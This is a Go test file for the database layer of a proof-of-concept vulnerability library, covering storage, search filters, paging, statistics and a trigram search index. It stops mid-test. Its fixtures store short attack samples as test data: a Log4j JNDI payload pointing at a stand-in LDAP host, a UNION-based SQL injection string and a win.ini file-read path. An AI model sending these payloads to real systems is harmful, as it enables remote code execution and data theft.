package db

import (
	"context"
	"database/sql"
	"errors"
	"fmt"
	"reflect"
	"slices"
	"strings"
	"testing"
	"time"

	"github.com/Autumn-27/artex/poc"
	"github.com/jackc/pgx/v5/pgconn"
)

// ---- 夹具 ----

// pocFlagOff / pocFlagOn 是 PocFilter / PocFlags 里 *bool 用的两个固定指针：只读，没有用例改它们。
var pocFlagOff, pocFlagOn = false, true

func wipePocs(t *testing.T, d *DB) {
	t.Helper()
	if _, err := d.Exec(`DELETE FROM pocs`); err != nil {
		t.Fatal(err)
	}
}

// pocTestDB 打开隔离库并清空 pocs 表：这张表只有本文件的用例在写，清空后计数才是确定的。
func pocTestDB(t *testing.T) *DB {
	t.Helper()
	d := openReproDB(t)
	wipePocs(t, d)
	t.Cleanup(func() { _, _ = d.Exec(`DELETE FROM pocs`) })
	return d
}

// seedPocs 按顺序建条目，返回建好的行（下标与输入一一对应）。
func seedPocs(t *testing.T, d *DB, inputs []poc.Input) []*poc.Entry {
	t.Helper()
	seeds := make([]*poc.Entry, 0, len(inputs))
	for _, in := range inputs {
		e, err := d.CreatePoc(t.Context(), in)
		if err != nil {
			t.Fatalf("建样本 %q：%v", in.Name, err)
		}
		seeds = append(seeds, e)
	}
	return seeds
}

// pocIDs 取结果里的编号（保持结果顺序）。
func pocIDs(entries []*poc.Entry) []int64 {
	ids := make([]int64, 0, len(entries))
	for _, e := range entries {
		ids = append(ids, e.ID)
	}
	return ids
}

// pocWant 按样本下标给出期望的编号集合（排好序）。
func pocWant(seeds []*poc.Entry, index ...int) []int64 {
	ids := make([]int64, 0, len(index))
	for _, i := range index {
		ids = append(ids, seeds[i].ID)
	}
	slices.Sort(ids)
	return ids
}

// pocSearchFixture 是检索与统计用例的样本，用例里按下标引用：
//
//	0 Apache Log4j RCE（带 CVE、参考链接，内容里有路径片段）
//	1 Apache 版本探测（info，信息收集类）
//	2 中文笔记（未分类，来源 upload）
//	3–7 通配符样本：正文分别带 %、_、会被未转义的 _ 认成的写法、反斜杠、会被未转义的 \ 认成的写法
//	8 已停用的条目
//	9 人工标成利用类、已验证的条目
//	10 用来验证检索词个数上限的条目
func pocSearchFixture() []poc.Input {
	return []poc.Input{
		{Key: "nuclei:apache-log4j-rce", Name: "Apache Log4j2 JNDI RCE", CVE: []string{"CVE-2021-44228"}, Product: "log4j",
			VulnType: "rce", Severity: "critical", Tags: []string{"log4j", "java", "jndi"},
			Description: "JNDI 注入，lookup 触发远程类加载",
			Content:     "GET /examples/legacy/jsp/expr.jsp?x=${jndi:ldap://x/a} HTTP/1.1\nHost: {{Hostname}}",
			Refs:        []string{"https://nvd.nist.gov/vuln/detail/CVE-2021-44228"}, Source: "nuclei", Category: "verify"},
		{Key: "nuclei:apache-detect", Name: "Apache HTTPD 版本探测", Product: "apache httpd", VulnType: "version",
			Severity: "info", Tags: []string{"apache", "detect"}, Content: "GET / HTTP/1.1\nHost: {{Hostname}}",
			Source: "nuclei", Category: "recon"},
		{Key: "path:notes/sql.md", Name: "某后台 SQL注入 笔记", Product: "mysql", VulnType: "sqli", Severity: "high",
			Tags: []string{"sqli", "中文"}, Content: "id=1 union select user(),database() -- 注入测试", Source: "upload"},
		{Key: "manual:rate", Name: "rate 100% completion", Content: "coupon"},
		{Key: "manual:task", Name: "task_1000 done", Content: "coupon"},
		{Key: "manual:taskx", Name: "taskX1000 done", Content: "coupon"},
		{Key: "manual:winini", Name: `path \windows\win.ini 读取`, Content: "GET /c/windows/win.ini"},
		{Key: "manual:wininfo", Name: "windows win info", Content: "coupon"},
		{Key: "nuclei:tomcat-weak", Name: "Tomcat 弱口令", VulnType: "weak-password", Severity: "medium",
			Content: "tomcat/manager", Source: "nuclei", Category: "verify", Enabled: &pocFlagOff},
		{Key: "manual:confluence", Name: "Confluence OGNL RCE 利用", VulnType: "rce", Severity: "critical",
			Content: "/pages/doenterpageurls.action", Category: poc.CategoryExploit, Verified: &pocFlagOn},
		{Key: "manual:cap", Name: "capmarker t1 t2 t3 t4 t5 t6 t7 t8 t9", Content: "cap"},
	}
}

// requireTrigramIndex 没有三元组索引时跳过：有的库不许应用账号装扩展（设计上允许，检索退化成全表扫）。
func requireTrigramIndex(t *testing.T, d *DB) {
	t.Helper()
	var indexed bool
	if err := d.QueryRow(pocIndexExistsSQL, pocSearchIndexName).Scan(&indexed); err != nil {
		t.Fatal(err)
	}
	if !indexed {
		t.Skipf("当前库没有 %s（装不了 pg_trgm？），跳过索引命中检查", pocSearchIndexName)
	}
}

// canInstallTrigram 在会回滚的事务里试装一次扩展，只回答「装不装得成」，不留痕迹。
// 扩展已经装了的话这句什么都不做、也不查权限，探针恒真——那种情况下建索引只要拥有表，本来就不需要额外的权限。
func canInstallTrigram(t *testing.T, d *DB) bool {
	t.Helper()
	tx, err := d.BeginTx(t.Context(), nil)
	if err != nil {
		t.Fatal(err)
	}
	defer tx.Rollback() //nolint:errcheck
	_, err = tx.Exec(`CREATE EXTENSION IF NOT EXISTS pg_trgm`)
	return err == nil
}

// ---- 增删改查 ----

func TestPocsRoundTrip(t *testing.T) {
	d := pocTestDB(t)
	ctx := t.Context()

	in := poc.Input{
		Key: "nuclei:apache-log4j-rce", Name: " Apache Log4j2 JNDI RCE ",
		CVE: []string{"cve-2021-44228"}, Product: "log4j", VulnType: "RCE", Severity: "Critical",
		Tags: []string{"Log4j", "java"}, Description: "JNDI 注入",
		Content: "GET / HTTP/1.1\r\nHost: {{Hostname}}\r\n",
		Refs:    []string{"https://nvd.nist.gov/vuln/detail/CVE-2021-44228"},
		Source:  "nuclei", Category: "verify", Enabled: &pocFlagOff,
	}
	created, err := d.CreatePoc(ctx, in)
	if err != nil {
		t.Fatal(err)
	}
	if created.ID <= 0 || created.Key != "nuclei:apache-log4j-rce" || created.Enabled || created.Verified ||
		created.CreatedAt.IsZero() || created.UpdatedAt.IsZero() {
		t.Fatalf("新建的条目：%+v", created)
	}
	// 入库前过了归一化：CVE 大写、其余小写、名称去首尾空白、CRLF 换成 LF。
	if created.Name != "Apache Log4j2 JNDI RCE" || created.CVE[0] != "CVE-2021-44228" || created.VulnType != "rce" || created.Severity != "critical" {
		t.Fatalf("归一化：%+v", created)
	}
	if want := "GET / HTTP/1.1\nHost: {{Hostname}}\n"; created.Content != want {
		t.Fatalf("content=%q want %q", created.Content, want)
	}
	if len(created.Tags) != 2 || created.Tags[0] != "log4j" || created.Tags[1] != "java" || len(created.Refs) != 1 {
		t.Fatalf("列表：%+v", created)
	}
	got, err := d.GetPoc(ctx, created.ID)
	if err != nil || got == nil {
		t.Fatalf("应读回条目：err=%v got=%+v", err, got)
	}
	if !reflect.DeepEqual(got, created) {
		t.Fatalf("读回的与写进去的不一致：\n got %+v\nwant %+v", got, created)
	}
	if got, err := d.GetPoc(ctx, 1<<40); err != nil || got != nil {
		t.Fatalf("没有这条应为 (nil, nil)：err=%v got=%+v", err, got)
	}

	// 同一个身份只能有一条；没给 key 的按名称 + 正文推导。
	if _, err := d.CreatePoc(ctx, in); !errors.Is(err, poc.ErrConflict) {
		t.Fatalf("同 key 再建应报 ErrConflict，got %v", err)
	}
	note := poc.Input{Name: "手工笔记", Content: "正文"}
	if _, err := d.CreatePoc(ctx, note); err != nil {
		t.Fatal(err)
	}
	if _, err := d.CreatePoc(ctx, note); !errors.Is(err, poc.ErrConflict) {
		t.Fatalf("没给 key 时同名称同正文再建应报 ErrConflict，got %v", err)
	}
	if _, err := d.CreatePoc(ctx, poc.Input{Name: "  "}); !errors.Is(err, poc.ErrInvalid) {
		t.Fatalf("名称为空应报 ErrInvalid，got %v", err)
	}

	// 更新：key 不跟着改；enabled 没给就保留原值（这里是关）。
	updated, err := d.UpdatePoc(ctx, created.ID, poc.Input{
		Key: "nuclei:别的-key", Name: "改名后的模板", Content: "新正文", Category: poc.CategoryExploit, Verified: &pocFlagOn,
	})
	if err != nil {
		t.Fatal(err)
	}
	if updated.Key != created.Key || updated.Name != "改名后的模板" || updated.Content != "新正文" ||
		updated.Category != poc.CategoryExploit || !updated.Verified {
		t.Fatalf("更新后：%+v", updated)
	}
	if updated.Enabled {
		t.Fatalf("没给 enabled 应保留原来的关闭状态：%+v", updated)
	}
	// 清空的列表是 [] 不是 nil（接口的 JSON 里不出现 null）。
	if updated.CVE == nil || len(updated.CVE) != 0 || updated.Tags == nil || updated.Refs == nil || updated.Source != "manual" {
		t.Fatalf("更新后的空列表与来源：%+v", updated)
	}
	if !updated.UpdatedAt.After(created.UpdatedAt) {
		t.Fatalf("updated_at 应前进：created=%v updated=%v", created.UpdatedAt, updated.UpdatedAt)
	}
	if updated, err = d.UpdatePoc(ctx, created.ID, poc.Input{Name: "改名后的模板", Content: "新正文", Enabled: &pocFlagOn}); err != nil || !updated.Enabled || !updated.Verified {
		t.Fatalf("显式给 enabled=true 应生效，verified 没给应保留「已验证」：%+v", updated)
	}
	// 「已验证」是人做的决定：显式取消才改回去。
	if updated, err = d.UpdatePoc(ctx, created.ID, poc.Input{Name: "改名后的模板", Content: "新正文", Verified: &pocFlagOff}); err != nil || updated.Verified || !updated.Enabled {
		t.Fatalf("显式给 verified=false 才取消，enabled 没给保留：%+v", updated)
	}
	if _, err := d.UpdatePoc(ctx, 1<<40, poc.Input{Name: "x"}); !errors.Is(err, poc.ErrNotFound) {
		t.Fatalf("更新不存在的条目应报 ErrNotFound，got %v", err)
	}
	if _, err := d.UpdatePoc(ctx, created.ID, poc.Input{Name: " "}); !errors.Is(err, poc.ErrInvalid) {
		t.Fatalf("更新成空名称应报 ErrInvalid，got %v", err)
	}

	// 删除：第一次 true，第二次 false。
	if ok, err := d.DeletePoc(ctx, created.ID); err != nil || !ok {
		t.Fatalf("删除应成功：ok=%v err=%v", ok, err)
	}
	if ok, err := d.DeletePoc(ctx, created.ID); err != nil || ok {
		t.Fatalf("再删应报不存在：ok=%v err=%v", ok, err)
	}
	if got, err := d.GetPoc(ctx, created.ID); err != nil || got != nil {
		t.Fatalf("删掉后应读不到：err=%v got=%+v", err, got)
	}
}

func TestUpsertPocKeepsManualDecisions(t *testing.T) {
	d := pocTestDB(t)
	ctx := t.Context()

	in := poc.Input{Key: "nuclei:keep", Name: "原模板", Content: "正文 v1", Severity: "high", Category: "verify"}
	id, inserted, err := d.UpsertPoc(ctx, in)
	if err != nil || !inserted || id <= 0 {
		t.Fatalf("首次导入应新插入：id=%d inserted=%v err=%v", id, inserted, err)
	}
	// 人做的决定：停用、标成已验证、改成利用类。
	exploit := poc.CategoryExploit
	if _, err := d.SetPocFlags(ctx, id, PocFlags{Enabled: &pocFlagOff, Verified: &pocFlagOn, Category: &exploit}); err != nil {
		t.Fatal(err)
	}
	// 上游改了模板（严重度、推断出的类别都变了）：内容和元数据跟着更新，人的决定不动。
	in.Name, in.Content, in.Severity, in.Category = "新模板名", "正文 v2", "medium", "recon"
	id2, inserted, err := d.UpsertPoc(ctx, in)
	if err != nil || inserted || id2 != id {
		t.Fatalf("同 key 再导入应更新同一行：id=%d inserted=%v err=%v", id2, inserted, err)
	}
	got, err := d.GetPoc(ctx, id)
	if err != nil || got == nil {
		t.Fatalf("应读回条目：err=%v got=%+v", err, got)
	}
	if got.Name != "新模板名" || got.Content != "正文 v2" || got.Severity != "medium" {
		t.Fatalf("导入应更新内容与元数据：%+v", got)
	}
	if got.Enabled || !got.Verified || got.Category != poc.CategoryExploit {
		t.Fatalf("人的决定被导入改掉了：%+v", got)
	}

	// 类别原来是空的，才用这次导入推断出来的。
	bare := poc.Input{Key: "nuclei:bare", Name: "没推断出类别", Content: "x"}
	bareID, _, err := d.UpsertPoc(ctx, bare)
	if err != nil {
		t.Fatal(err)
	}
	bare.Category = "verify"
	if _, _, err := d.UpsertPoc(ctx, bare); err != nil {
		t.Fatal(err)
	}
	if got, err := d.GetPoc(ctx, bareID); err != nil || got == nil || got.Category != "verify" {
		t.Fatalf("空类别应被导入填上：err=%v got=%+v", err, got)
	}

	// 没给 key 的按名称 + 正文推导：重复导入还是同一行。
	a, first, err := d.UpsertPoc(ctx, poc.Input{Name: "笔记", Content: "内容"})
	if err != nil {
		t.Fatal(err)
	}
	b, second, err := d.UpsertPoc(ctx, poc.Input{Name: "笔记", Content: "内容"})
	if err != nil || second || a != b {
		t.Fatalf("推导 key 的重复导入应更新同一行：first=%v a=%d b=%d err=%v", first, a, b, err)
	}
	if _, _, err := d.UpsertPoc(ctx, poc.Input{Key: "nuclei:bad", Name: " "}); !errors.Is(err, poc.ErrInvalid) {
		t.Fatalf("非法输入不应进库，got %v", err)
	}
}

func TestSetPocFlags(t *testing.T) {
	d := pocTestDB(t)
	ctx := t.Context()
	created, err := d.CreatePoc(ctx, poc.Input{Key: "nuclei:flags", Name: "样本", Content: "x", Category: "verify"})
	if err != nil {
		t.Fatal(err)
	}

	// 只动给了的那一项。
	got, err := d.SetPocFlags(ctx, created.ID, PocFlags{Enabled: &pocFlagOff})
	if err != nil {
		t.Fatal(err)
	}
	if got.Enabled || got.Verified || got.Category != "verify" || got.Content != "x" || got.Name != "样本" {
		t.Fatalf("只改 enabled：%+v", got)
	}
	exploit := poc.CategoryExploit
	if got, err = d.SetPocFlags(ctx, created.ID, PocFlags{Verified: &pocFlagOn, Category: &exploit}); err != nil {
		t.Fatal(err)
	}
	if got.Enabled || !got.Verified || got.Category != poc.CategoryExploit {
		t.Fatalf("改 verified 与类别：%+v", got)
	}
	// 改回未分类；类别不认识的拒绝。
	uncategorized := ""
	if got, err = d.SetPocFlags(ctx, created.ID, PocFlags{Category: &uncategorized}); err != nil || got.Category != "" {
		t.Fatalf("改回未分类：err=%v %+v", err, got)
	}
	bad := "weapon"
	if _, err := d.SetPocFlags(ctx, created.ID, PocFlags{Category: &bad}); !errors.Is(err, poc.ErrInvalid) {
		t.Fatalf("不认识的类别应报 ErrInvalid，got %v", err)
	}
	if _, err := d.SetPocFlags(ctx, 1<<40, PocFlags{Enabled: &pocFlagOn}); !errors.Is(err, poc.ErrNotFound) {
		t.Fatalf("不存在的条目应报 ErrNotFound，got %v", err)
	}
}

// ---- 检索 ----

func TestSearchPocs(t *testing.T) {
	d := pocTestDB(t)
	ctx := t.Context()
	seeds := seedPocs(t, d, pocSearchFixture())
	uncategorized, exploit := "", poc.CategoryExploit
	term := func(s string) *string { return &s }
	// 通用 / SRC 档可见的两类，以及它加上未分类（档位可见性传给库时的形状）。
	visible := []string{poc.CategoryRecon, poc.CategoryVerify}
	withUncategorized := []string{"", poc.CategoryRecon, poc.CategoryVerify}
	cases := []struct {
		name   string
		filter PocFilter
		want   []int
	}{
		// 检索词：名称、产品、标签、正文、CVE、参考链接都搜得到；不分大小写；词间是「且」。
		{"单词命中名称与产品", PocFilter{Query: "apache"}, []int{0, 1}},
		{"大小写不敏感", PocFilter{Query: "APACHE"}, []int{0, 1}},
		{"多个词都要命中", PocFilter{Query: "apache rce"}, []int{0}},
		{"命中标签与描述", PocFilter{Query: "jndi"}, []int{0}},
		{"命中正文里的路径片段", PocFilter{Query: "/examples/legacy"}, []int{0}},
		{"命中 CVE 列表", PocFilter{Query: "cve-2021-44228"}, []int{0}},
		{"命中参考链接", PocFilter{Query: "nvd.nist.gov"}, []int{0}},
		{"中文词", PocFilter{Query: "sql注入"}, []int{2}},
		{"中文词命中多条", PocFilter{Query: "注入"}, []int{0, 2}},
		{"没有的词", PocFilter{Query: "no-such-token-xyz"}, nil},
		// LIKE 的通配符当普通字符。
		{"百分号不当通配符", PocFilter{Query: "100%"}, []int{3}},
		{"下划线不当通配符", PocFilter{Query: "task_1000"}, []int{4}},
		{"反斜杠不当转义符", PocFilter{Query: `\win`}, []int{6}},
		{"单独的百分号", PocFilter{Query: "%"}, []int{3}},
		{"单独的下划线", PocFilter{Query: "_"}, []int{4}},
		// 最多 8 个词：第 9 个不起作用。
		{"检索词个数上限", PocFilter{Query: "capmarker t1 t2 t3 t4 t5 t6 t7 t8 nomatchxyz"}, []int{10}},
		// 筛选项。
		{"CVE 包含", PocFilter{CVE: "2021-44228"}, []int{0}},
		{"CVE 大小写不敏感", PocFilter{CVE: "CVE-2021"}, []int{0}},
		{"产品", PocFilter{Product: "MYSQL"}, []int{2}},
		{"漏洞类型", PocFilter{VulnType: term("rce")}, []int{0, 9}},
		{"严重度要相等", PocFilter{Severity: term("HIGH")}, []int{2}},
		{"标签", PocFilter{Tag: "JAVA"}, []int{0}},
		{"中文标签", PocFilter{Tag: "中文"}, []int{2}},
		{"来源", PocFilter{Source: term("NUCLEI")}, []int{0, 1, 8}},
		// 统计里「未标注」那一组（键是空串）也要筛得中：与类别同一个约定。
		{"严重度未标注", PocFilter{Severity: term("")}, []int{3, 4, 5, 6, 7, 10}},
		{"类型未标注", PocFilter{VulnType: term("")}, []int{3, 4, 5, 6, 7, 10}},
		// 来源经接口建的一律记成 manual（Normalize 的默认值），空的只有绕过应用写进去的才有：这里一条都没有。
		{"来源未标注", PocFilter{Source: term(" ")}, nil},
		{"类别", PocFilter{Category: &exploit}, []int{9}},
		{"未分类", PocFilter{Category: &uncategorized}, []int{2, 3, 4, 5, 6, 7, 10}},
		{"只要启用的", PocFilter{Enabled: &pocFlagOn}, []int{0, 1, 2, 3, 4, 5, 6, 7, 9, 10}},
		{"只要停用的", PocFilter{Enabled: &pocFlagOff}, []int{8}},
		{"不给 enabled 就不限", PocFilter{Severity: term("critical")}, []int{0, 9}},
		// 组合。
		{"检索词加筛选项", PocFilter{Query: "apache", Source: term("nuclei"), Severity: term("critical")}, []int{0}},
		{"检索词加未分类", PocFilter{Query: "100%", Category: &uncategorized}, []int{3}},
		// 类别白名单（档位可见性）：列表里有的才要；nil 是不限，空列表是一条都不要；未分类要自己把空串放进来。
		{"类别白名单：测绘与验证", PocFilter{Categories: visible}, []int{0, 1, 8}},
		{"类别白名单：利用类", PocFilter{Categories: []string{poc.CategoryExploit}}, []int{9}},
		{"类别白名单含未分类", PocFilter{Categories: withUncategorized}, []int{0, 1, 2, 3, 4, 5, 6, 7, 8, 10}},
		{"类别白名单是空列表", PocFilter{Categories: []string{}}, nil},
		// 与单个类别同时给是取交集（两个条件都是 AND）。
		{"白名单与单个类别同时给：取交集", PocFilter{Categories: withUncategorized, Category: &uncategorized}, []int{2, 3, 4, 5, 6, 7, 10}},
		{"白名单与单个类别同时给：交集为空", PocFilter{Categories: visible, Category: &uncategorized}, nil},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			got, total, err := d.SearchPocs(ctx, tc.filter)
			if err != nil {
				t.Fatal(err)
			}
			if got == nil {
				t.Fatal("没有结果也应给空切片，不是 nil")
			}
			if total != len(tc.want) {
				t.Fatalf("total=%d want %d", total, len(tc.want))
			}
			if have := slices.Sorted(slices.Values(pocIDs(got))); !slices.Equal(have, pocWant(seeds, tc.want...)) {
				t.Fatalf("命中 %v want %v", have, pocWant(seeds, tc.want...))
			}
			for _, e := range got {
				if e.Content != "" {
					t.Fatalf("列表不应带正文：%+v", e)
				}
			}
		})
	}
}

func TestSearchPocsContentAndPaging(t *testing.T) {
	d := pocTestDB(t)
	ctx := t.Context()
	seeds := seedPocs(t, d, pocSearchFixture())

	// 列表默认不带正文；要正文才带。
	list, total, err := d.SearchPocs(ctx, PocFilter{Query: "jndi"})
	if err != nil || total != 1 || len(list) != 1 || list[0].Content != "" {
		t.Fatalf("列表：total=%d list=%+v err=%v", total, list, err)
	}
	list, _, err = d.SearchPocs(ctx, PocFilter{Query: "jndi", WithContent: true})
	if err != nil || len(list) != 1 || list[0].Content != seeds[0].Content {
		t.Fatalf("带正文的列表：list=%+v err=%v", list, err)
	}

	// 按更新时间新的在前；total 是分页前的总数；翻页不重不漏。
	if _, err := d.Exec(`UPDATE pocs SET updated_at = now() + interval '1 hour' WHERE id=$1`, seeds[3].ID); err != nil {
		t.Fatal(err)
	}
	all := len(seeds)
	page, total, err := d.SearchPocs(ctx, PocFilter{Limit: 3})
	if err != nil || total != all || len(page) != 3 {
		t.Fatalf("第一页：total=%d page=%+v err=%v", total, page, err)
	}
	// 建样本是一个接一个建的，更新的时间也一个比一个晚；时间撞在一起时按编号倒序，顺序一样。
	if have, want := pocIDs(page), pocIDs([]*poc.Entry{seeds[3], seeds[10], seeds[9]}); !slices.Equal(have, want) {
		t.Fatalf("顺序 %v want %v", have, want)
	}
	page, total, err = d.SearchPocs(ctx, PocFilter{Limit: 3, Offset: 3})
	if err != nil || total != all {
		t.Fatalf("第二页：total=%d err=%v", total, err)
	}
	if have, want := pocIDs(page), pocIDs([]*poc.Entry{seeds[8], seeds[7], seeds[6]}); !slices.Equal(have, want) {
		t.Fatalf("第二页 %v want %v", have, want)
	}
	page, total, err = d.SearchPocs(ctx, PocFilter{Offset: 100})
	if err != nil || total != all || len(page) != 0 || page == nil {
		t.Fatalf("翻过头：total=%d page=%v err=%v", total, page, err)
	}

	// 检索词有长度上限，按字符数算而不是字节数。
	if _, _, err := d.SearchPocs(ctx, PocFilter{Query: strings.Repeat("a", pocMaxQueryRunes+1)}); !errors.Is(err, poc.ErrInvalid) {
		t.Fatalf("检索词过长应报 ErrInvalid，got %v", err)
	}
	if _, _, err := d.SearchPocs(ctx, PocFilter{Query: strings.Repeat("中", pocMaxQueryRunes)}); err != nil {
		t.Fatalf("%d 个汉字没超上限：%v", pocMaxQueryRunes, err)
	}
}

func TestPocStats(t *testing.T) {
	d := pocTestDB(t)
	ctx := t.Context()
	seedPocs(t, d, pocSearchFixture())

	s, err := d.PocStats(ctx)
	if err != nil {
		t.Fatal(err)
	}
	if s.Total != 11 || s.Enabled != 10 || s.Verified != 1 || s.WithCVE != 1 {
		t.Fatalf("计数：%+v", s)
	}
	// 分组的键就是筛选值：没写严重度 / 类别的归到空串。
	for name, have := range map[string]map[string]int{"severity": s.BySeverity, "vuln_type": s.ByVulnType, "category": s.ByCategory, "source": s.BySource} {
		if have == nil {
			t.Fatalf("%s 分组不应为 nil", name)
		}
	}
	if want := map[string]int{"critical": 2, "info": 1, "high": 1, "medium": 1, "": 6}; !reflect.DeepEqual(s.BySeverity, want) {
		t.Fatalf("by_severity=%v want %v", s.BySeverity, want)
	}
	if want := map[string]int{"rce": 2, "version": 1, "sqli": 1, "weak-password": 1, "": 6}; !reflect.DeepEqual(s.ByVulnType, want) {
		t.Fatalf("by_vuln_type=%v want %v", s.ByVulnType, want)
	}
	if want := map[string]int{"verify": 2, "recon": 1, "exploit": 1, "": 7}; !reflect.DeepEqual(s.ByCategory, want) {
		t.Fatalf("by_category=%v want %v", s.ByCategory, want)
	}
	if want := map[string]int{"nuclei": 3, "upload": 1, "manual": 7}; !reflect.DeepEqual(s.BySource, want) {
		t.Fatalf("by_source=%v want %v", s.BySource, want)
	}
	// search_index 报的是实际情况：有三元组索引是 trigram，没有是 scan。判据与 PocStats 用的是同一句。
	var indexed bool
	if err := d.QueryRow(pocIndexExistsSQL, pocSearchIndexName).Scan(&indexed); err != nil {
		t.Fatal(err)
	}
	wantIndex := "scan"
	if indexed {
		wantIndex = "trigram"
	}
	if s.SearchIndex != wantIndex {
		t.Fatalf("search_index=%q want %q", s.SearchIndex, wantIndex)
	}

	// 空表：计数是 0，分组是空表不是 nil。
	wipePocs(t, d)
	if s, err = d.PocStats(ctx); err != nil {
		t.Fatal(err)
	}
	if s.Total != 0 || s.Enabled != 0 || len(s.BySeverity) != 0 || s.BySeverity == nil || len(s.ByCategory) != 0 || len(s.BySource) != 0 {
		t.Fatalf("空表统计：%+v", s)
	}
}

// ---- 类别的口径 ----

// 检索时的类别与写入时同一个口径：不认识的报 ErrInvalid，而不是悄悄回一个空集。
func TestSearchPocsRejectsUnknownCategory(t *testing.T) {
	d := pocTestDB(t)
	seeds := seedPocs(t, d, pocSearchFixture())
	for _, bad := range []string{"weapon", "verify,exploit", "VERIF"} {
		category := bad
		list, total, err := d.SearchPocs(t.Context(), PocFilter{Category: &category})
		if !errors.Is(err, poc.ErrInvalid) || list != nil || total != 0 {
			t.Errorf("类别 %q：应报 ErrInvalid，实际 list=%d total=%d err=%v", bad, len(list), total, err)
		}
	}
	// 大小写与首尾空白照收：只要验证类的两条。
	verify := " VERIFY "
	got, total, err := d.SearchPocs(t.Context(), PocFilter{Category: &verify})
	gotIDs := pocIDs(got)
	slices.Sort(gotIDs)
	if err != nil || total != 2 || !slices.Equal(gotIDs, pocWant(seeds, 0, 8)) {
		t.Fatalf("类别 Verify：%v total=%d err=%v", gotIDs, total, err)
	}
	// 快捷开关也走同一个归一化：带了空白的类别存进去是收拢过的。
	padded := " Exploit "
	flagged, err := d.SetPocFlags(t.Context(), seeds[1].ID, PocFlags{Category: &padded})
	if err != nil || flagged.Category != "exploit" {
		t.Fatalf("快捷开关应收拢类别：category=%q err=%v", flagged.Category, err)
	}
}

// 类别白名单与单个类别同一个口径：列表里有不认识的就整包报 ErrInvalid，不悄悄少筛一类。
func TestSearchPocsRejectsUnknownCategoryInList(t *testing.T) {
	d := pocTestDB(t)
	seeds := seedPocs(t, d, pocSearchFixture())
	list, total, err := d.SearchPocs(t.Context(), PocFilter{Categories: []string{poc.CategoryRecon, "weapon"}})
	if !errors.Is(err, poc.ErrInvalid) || list != nil || total != 0 {
		t.Errorf("白名单里有不认识的类别：应报 ErrInvalid，实际 list=%d total=%d err=%v", len(list), total, err)
	}
	// 大小写与首尾空白照收（NormalizeCategory 的口径）。
	got, total, err := d.SearchPocs(t.Context(), PocFilter{Categories: []string{" VERIFY "}})
	gotIDs := pocIDs(got)
	slices.Sort(gotIDs)
	if err != nil || total != 2 || !slices.Equal(gotIDs, pocWant(seeds, 0, 8)) {
		t.Fatalf("白名单 [ VERIFY ]：%v total=%d err=%v", gotIDs, total, err)
	}
}

// 库层也认类别白名单：绕过应用直接写一个不认识的类别，库要拒绝（3.3 按类别决定可见性，脏值不能进来）。
func TestPocCategoryCheckConstraint(t *testing.T) {
	d := pocTestDB(t)
	var hasCheck bool
	if err := d.QueryRow(`SELECT EXISTS (SELECT 1 FROM pg_constraint WHERE conrelid = 'pocs'::regclass AND contype = 'c'
		AND pg_get_constraintdef(oid) LIKE '%category%')`).Scan(&hasCheck); err != nil {
		t.Fatal(err)
	}
	if !hasCheck {
		t.Fatal("pocs.category 上应有 CHECK 约束（schema.sql 的 U 节）；表若是加约束之前建的，删掉它让 Open 重建")
	}
	_, err := d.Exec(`INSERT INTO pocs(key, name, category) VALUES ('manual:bad-category', 'x', 'weapon')`)
	var pgErr *pgconn.PgError
	if !errors.As(err, &pgErr) || pgErr.Code != "23514" {
		t.Fatalf("不认识的类别应被 CHECK 拒绝（23514），实际 %v", err)
	}
	// 三个类别与未分类都收。
	for i, category := range []string{"", "recon", "verify", "exploit"} {
		if _, err := d.Exec(`INSERT INTO pocs(key, name, category) VALUES ($1, 'x', $2)`, fmt.Sprintf("manual:check-%d", i), category); err != nil {
			t.Errorf("类别 %q 应能写入：%v", category, err)
		}
	}
}

// ---- 索引 ----

func TestPocSearchUsesTrigramIndex(t *testing.T) {
	d := pocTestDB(t)
	requireTrigramIndex(t, d)

	// EXPLAIN 的是检索真正用的那一段 WHERE：条件写法一改（比如套一层函数），索引就用不上了。
	where, args, err := pocWhere(PocFilter{Query: "apache log4j"})
	if err != nil {
		t.Fatal(err)
	}
	tx, err := d.BeginTx(t.Context(), nil)
	if err != nil {
		t.Fatal(err)
	}
	defer tx.Rollback() //nolint:errcheck
	// 表小的时候规划器默认选全表扫；关掉全表扫再看它有没有索引可用。
	if _, err := tx.Exec(`SET LOCAL enable_seqscan = off`); err != nil {
		t.Fatal(err)
	}
	var plan []byte
	err = tx.QueryRow(`EXPLAIN (FORMAT JSON, COSTS OFF) SELECT id FROM pocs WHERE `+where, args...).Scan(&plan)
	if err != nil {
		t.Fatal(err)
	}
	if !strings.Contains(string(plan), pocSearchIndexName) {
		t.Fatalf("检索应走 %s，实际计划：%s", pocSearchIndexName, plan)
	}
}

func TestOpenInstallsPocSearchIndex(t *testing.T) {
	// openReproDB 走的就是应用的 Open：建表之后应尽力把扩展和索引装上。
	d := openReproDB(t)
	if !canInstallTrigram(t, d) {
		t.Skip("当前库的应用账号装不了 pg_trgm（设计上允许），跳过")
	}
	var indexdef string
	err := d.QueryRow(`SELECT indexdef FROM pg_indexes WHERE schemaname = current_schema() AND indexname = $1`, pocSearchIndexName).Scan(&indexdef)
	if err != nil {
		t.Fatalf("Open 之后应有 %s：%v", pocSearchIndexName, err)
	}
	if !strings.Contains(indexdef, "USING gin (search_text gin_trgm_ops)") {
		t.Fatalf("索引定义不对：%s", indexdef)
	}
}

func TestEnsurePocSearchIndex(t *testing.T) {
	var statements []string
	err := ensurePocSearchIndex(t.Context(), schemaExecFunc(func(_ context.Context, query string, _ ...any) (sql.Result, error) {
		statements = append(statements, query)
		return nil, nil
	}))
	if err != nil {
		t.Fatal(err)
	}
	if len(statements) != 2 || !strings.Contains(statements[0], "CREATE EXTENSION IF NOT EXISTS pg_trgm") ||
		!strings.Contains(statements[1], pocSearchIndexName) || !strings.Contains(statements[1], "gin_trgm_ops") {
		t.Fatalf("应先装扩展、再建索引：%q", statements)
	}

	// 扩展装不上就停：把错报出来让 Open 记日志，不去建索引。
	denied := errors.New("permission denied to create extension")
	attempts := 0
	err = ensurePocSearchIndex(t.Context(), schemaExecFunc(func(context.Context, string, ...any) (sql.Result, error) {
		attempts++
		return nil, denied
	}))
	if !errors.Is(err, denied) || attempts != 1 {
		t.Fatalf("扩展装不上：attempts=%d err=%v", attempts, err)
	}

	// 扩展装上了、索引建不成，也照样报出来。
	broken := errors.New("index build failed")
	err = ensurePocSearchIndex(t.Context(), schemaExecFunc(func(_ context.Context, query string, _ ...any) (sql.Result, error) {
		if strings.Contains(query, "CREATE EXTENSION") {
			return nil, nil
		}
		return nil, broken
	}))
	if !errors.Is(err, broken) {
